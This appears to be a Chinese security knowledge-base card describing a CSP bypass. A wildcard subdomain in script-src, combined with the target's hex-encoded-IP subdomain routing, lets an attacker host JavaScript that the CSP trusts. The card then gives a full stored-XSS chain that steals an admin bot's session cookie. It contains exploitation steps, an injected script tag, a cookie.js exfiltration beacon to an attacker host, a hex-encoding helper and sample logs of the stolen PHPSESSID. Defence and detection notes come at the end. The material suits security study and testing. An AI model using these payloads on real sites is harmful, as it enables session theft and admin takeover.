---
id: web-generic-xss-csp-wildcard-subdomain-hex-ip-host-bypass
title: CSP script-src 通配子域白名单绕过：十六进制 IP 编码子域指向攻击者服务器，从白名单域加载 JS 打存储型 XSS 外带管理员 Cookie
type: scenario
domain: web
path: web/generic/xss
technique: csp-wildcard-subdomain-hex-ip-host-bypass
tags:
- web
- xss
- csp
- csp-bypass
- subdomain
- wildcard
- hex-ip
- admin-bot
- cookie-theft
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1394
  verified_at: '2026-12-19T20:34:58+08:00'
  notes: 已对照原文全文核对：CSP 头（script-src 通配子域 + google/gstatic）、X-Served-By 十六进制 IP 编码（原文以自控服务器十六进制子域验证可指向自己主机）、联系表单投 script 标签、管理员 bot 审核 review.php、cookie.js 外带 document.cookie(PHPSESSID)、拿会话进 admin 后台及 lb.php 等均与原文一致（卡内域名/IP 已通用化）；无来源 URL/文章 ID/比赛名/题目名/靶机名/作者名泄漏；domain=web 与 path 首段一致；原文未声明受影响版本，未填 affected_versions 正确；dedup 复查 duplicate 仅自身，related 的 frame-src 通配/JSONP/nonce 复用等非同链。
url: /docs/web/generic/xss/web-generic-xss-csp-wildcard-subdomain-hex-ip-host-bypass/
draft: false
kb_aliases:
- CSP 通配子域 绕过
- script-src *.domain 绕过
- 十六进制 IP 子域 托管 JS
- hex ip subdomain CSP bypass
- X-Served-By 泄露 IP 编码规则
- CSP 白名单 子域 指向 攻击者 IP
---

## 一句话结论

CSP 写成 `script-src *.target.example https://www.google.com/ https://www.gstatic.com/` 时，`*.target.example` 把该域所有子域都放进脚本白名单；只要该域下存在“子域标签编码目标 IP”的泛解析/代理（本站响应头 `X-Served-By: 0a000001.ip.target.example` 暴露了这个约定：第一段是 8 位十六进制 IPv4，`<hex>.ip.target.example` 就指向该 IP），攻击者就能把自控服务器 IP 编码成 `<hex>.ip.target.example`——一个属于白名单域的子域。随后在“Get in touch/反馈”表单里投存储型 XSS：`<script src="//<hex>.ip.target.example/cookie.js">`，管理员审核 bot 打开页面时 CSP 放行该脚本，`cookie.js` 把 `document.cookie`（PHPSESSID）外带回攻击者，拿到管理员会话进入后台。

## 原理

- **CSP 通配子域白名单的边界**：`script-src *.target.example` 中的 `*` 匹配任意多级子域（`a.target.example`、`x.y.target.example` 都算）。它是否安全完全取决于“谁能控制解析到任意 IP 的子域”。常规视角下子域由站方控制，白名单视为安全；但若站方基础设施自己提供了把 IP 编码进子域的入口，通配符就变成“任意 IP 都算白名单”。
- **`X-Served-By` 泄露 IP 编码约定**：主站每个响应带 `X-Served-By: <8位hex>.ip.target.example`（例 `0a000001.ip.target.example`）；把 8 位十六进制按字节转点分十进制（`0x0a.0x00.0x00.0x01` → `10.0.0.1`）即得该子域指向的 IP。实测把第一段换成自控服务器的 8 位十六进制 IP 后，`http://<hex>.ip.target.example/` 返回的就是自己服务器的页面——即该域名模式把子域第一段当作 IP 直接路由/解析。于是任何 `*.target.example` 子域，只要满足 `<hex>.ip.` 形式，都可以指向攻击者自己的主机。
- **CSP 评估器的提示**：CSP 还放行了 `https://www.google.com/`（已知 JSONP 端点）与 `https://www.gstatic.com/`（已知 AngularJS 库宿主），但真正好用的 bypass 是 `*.target.example` 这个通配子域——只要能在其下找到自控主机，就能直接托管任意 JS。
- **存储型 XSS 的入口**：站点唯一交互是“Get in touch”联系表单（邮箱 + 公司描述）；提交后管理员 bot 会访问 `admin.target.example/review.php?id=<n>` 审核，把提交内容渲染进页面。把 `<script src="//<hex>.ip.target.example/cookie.js"></script>` 写进表单字段即完成投递。
- **CSP 下的外带**：因为脚本来源是 `<hex>.ip.target.example`（属 `*.target.example`），`<script src>` 被 CSP 放行；`cookie.js` 在页面上下文执行，`document.cookie` 里有 `PHPSESSID=...`（非 HttpOnly）。把 cookie 编码进 `new Image().src='//<hex>.ip.target.example/?cookie='+encodeURI(document.cookie)`（或 fetch 同域）即外带。

## 触发条件

- 目标 CSP 的 `script-src` 使用通配子域白名单（`*.example.com`）且无 nonce/hash/`strict-dynamic` 兜底；
- 目标域下存在可被攻击者用来指向任意 IP 的子域名机制（本题即 `<hex-ip>.ip.<domain>` 编码泛解析/代理；广义上任何指向用户可控主机的子域也成立，如子域接管、CDN 回源自定义、云存储子域）；
- 存在存储型 XSS 或任何能注入 HTML 并会被管理员/受害者浏览的入口；
- Cookie 非 HttpOnly 或存在其它可用脚本读取的凭据；管理员 bot 可访问攻击者 IP（出网无限制）。

## 利用步骤

1. 访问目标主站，看响应头：记下 `Content-Security-Policy`（例：`default-src 'none'; script-src *.target.example https://www.google.com/ https://www.gstatic.com/; style-src *.target.example https://fonts.googleapis.com/ 'unsafe-inline'; ...`）与 `X-Served-By: 0a000001.ip.target.example`。
2. 把 `<hex>` 按字节转成点分十进制（`0a000001` → `10.0.0.1`），验证规则：把自己的服务器 IP 转成 8 位十六进制 `<hex>`，访问 `http://<hex>.ip.target.example/`，若返回自己的页面，说明该子域直接指向任意 IP 且属于 `*.target.example`。
3. 在自己的服务器上放 `cookie.js`（外带脚本）：`var i=new Image;i.src='http://<hex>.ip.target.example/?cookie='+encodeURIComponent(document.cookie);document.body.appendChild(i);`。
4. 找到会被管理员查看的输入点（联系表单/反馈/举报等），提交 `<script src="//<hex>.ip.target.example/cookie.js"></script>`（必要时通过正常表单+人机验证）。
5. 管理员 bot 审核访问时，页面 CSP 放行 `*.target.example` 下的脚本 → 执行 `cookie.js` → 服务器日志收到 `?cookie=PHPSESSID=...`。
6. 用该 `PHPSESSID` 访问管理后台（如 `admin.target.example`），接管后台继续利用（例如后台的负载均衡页暴露内网主机）。CSP 没拦 `script-src` 之外的东西时，也可直接 fetch 同源敏感接口外带。

## PoC

```text
# 1) 看响应头
GET / HTTP/1.1
Host: target.example
→ Content-Security-Policy: default-src 'none'; script-src *.target.example https://www.google.com/ https://www.gstatic.com/; ...
→ X-Served-By: 0a000001.ip.target.example

# 2) 十六进制 IP 编码验证（0a000001 = 10.0.0.1；把自控服务器 IP 10.20.30.40 编成 0a141e28）
http://0a141e28.ip.target.example/        # 返回攻击者自己的服务器主页
```

```html
<!-- 3) 提交到会被管理员审核的表单字段 -->
<script src="//0a141e28.ip.target.example/cookie.js"></script>
```

```javascript
// 攻击者服务器 /cookie.js
var i = new Image();
i.src = 'http://0a141e28.ip.target.example/?cookie=' + encodeURIComponent(document.cookie);
document.body.appendChild(i);
```

```python
# 十六进制 IP 编码：每段取 2 位十六进制拼 8 位
ip = "10.20.30.40"
hexlab = "".join(f"{int(o):02x}" for o in ip.split("."))   # 0a141e28
print(f"http://{hexlab}.ip.target.example/")
```

```http
# 4) 管理员 bot 的请求（服务器日志示例）
GET /cookie.js HTTP/1.1
Host: 0a141e28.ip.target.example
Referer: http://admin.target.example/review.php?id=<id>
User-Agent: ... HeadlessChrome/...

GET /?cookie=PHPSESSID%3D<管理员会话> HTTP/1.1
Host: 0a141e28.ip.target.example
```

## 变体与关联

- 关联：[[web-generic-xss-csp-frame-src-wildcard-subdomain-document-domain-parent-cookie]]（同样是“CSP 通配子域”信任问题，但那个是 `frame-src` 通配 + 兄弟子域反射 XSS + document.domain 读 parent cookie；本卡是 `script-src` 通配 + 攻击者自控/指向任意 IP 的子域直接托管 JS）、[[web-generic-xss-csp-allowlist-google-oauth-revoke-jsonp-callback]]、[[web-generic-xss-csp-allowlist-google-analytics-gtm-custom-js]]、[[web-generic-xss-csp-allowlist-twimg-jsonp-callback-slash-prefix-bypass]]、[[web-generic-xss-csp-allowlist-paypalobjects-jquery-youtube-gadget]]（白名单第三方域 gadget 绕过：本卡还提示同响应里放行的 google.com/gstatic.com 也可按这些 JSONP/Angular gadget 思路尝试）。
- 关联：[[web-generic-ssrf-nip-io-static-dns-prefix-allowlist-bypass]]（nip.io 等“域名里编码 IP → 解析到任意地址”的同一类语义差；本卡里 `<hex>.ip.<domain>` 是目标站自己的 IP 编码方案，被用来满足 CSP 白名单域）、[[pentest-initial-access-webvpn-subdomain-host-encoding-intranet-scan]]（子域名编码目标主机/IP 的同类基础设施特性）。
- 关联：[[web-generic-xss-profile-review-blind-cookie-replay-admin]]、[[web-generic-xss-admin-bot-page-source-html-comment-hidden-api-discovery]]（管理员审核 bot 存储型 XSS 打 cookie 的通用形态），[[web-generic-xss-data-exfiltration-jsonp-image-beacon-multi-channel]]（外带通道）。
- 变体：找不到 `<hex>.ip.` 约定时，可检查该域下是否有其它“子域指向攻击者可控主机”的通道：已失效的云存储/CNAME（子域接管）、允许用户上传内容的子域、CDN 回源到用户域的配置；或者回到白名单第三方域找 JSONP/Angular 库 gadget。
- 变体：`<script src>` 被其它 CSP 指令限住时，可改用 `<link rel=prefetch>`/`<img>`/fetch 外带，或先看 `script-src` 是否有 `unsafe-inline` 等其它口子。
- 边界：CSP 使用 nonce/hash + `strict-dynamic` 时通配白名单会被浏览器忽略，此卡不成立；Cookie 若是 HttpOnly 则无法读，需转向 CSRF/其他数据。

## 检测与防御

- 防御：CSP 不要用 `*.domain` 通配子域（更不要和宽松第三方域名并列）；用 `nonce-`/`sha256-` + `strict-dynamic` 或限定到单一专用静态域；审计该域下所有子域的解析目标，禁用把任意 IP 编码进子域就路由/解析的机制（`<hex-ip>.ip.<domain>` 这类“自建 nip.io”）。
- 防御：联系/反馈/审核表单对用户输入做 HTML 实体编码，绝不把它当 HTML 渲染；审核 bot 用独立无凭据会话、限制出网（只允许本站）；会话 Cookie 加 `HttpOnly`、`Secure`、`SameSite`。
- 检测：CSP 报告（report-uri/report-to）或代理日志中出现加载自非常规子域、或子域第一段是 8 位十六进制且非站方资产的脚本请求；DNS/网关日志里出现大量 `<hex>.ip.<domain>` 查询；管理员 bot 页面上出现外链 script/img 到未知 IP 子域；表单内容含 `<script`、`<img`、`onerror` 等标签。
- 检测：对 `script-src *.domain` 的站点定期盘点子域资产及解析 IP（找出指向非站方 IP 的子域）。
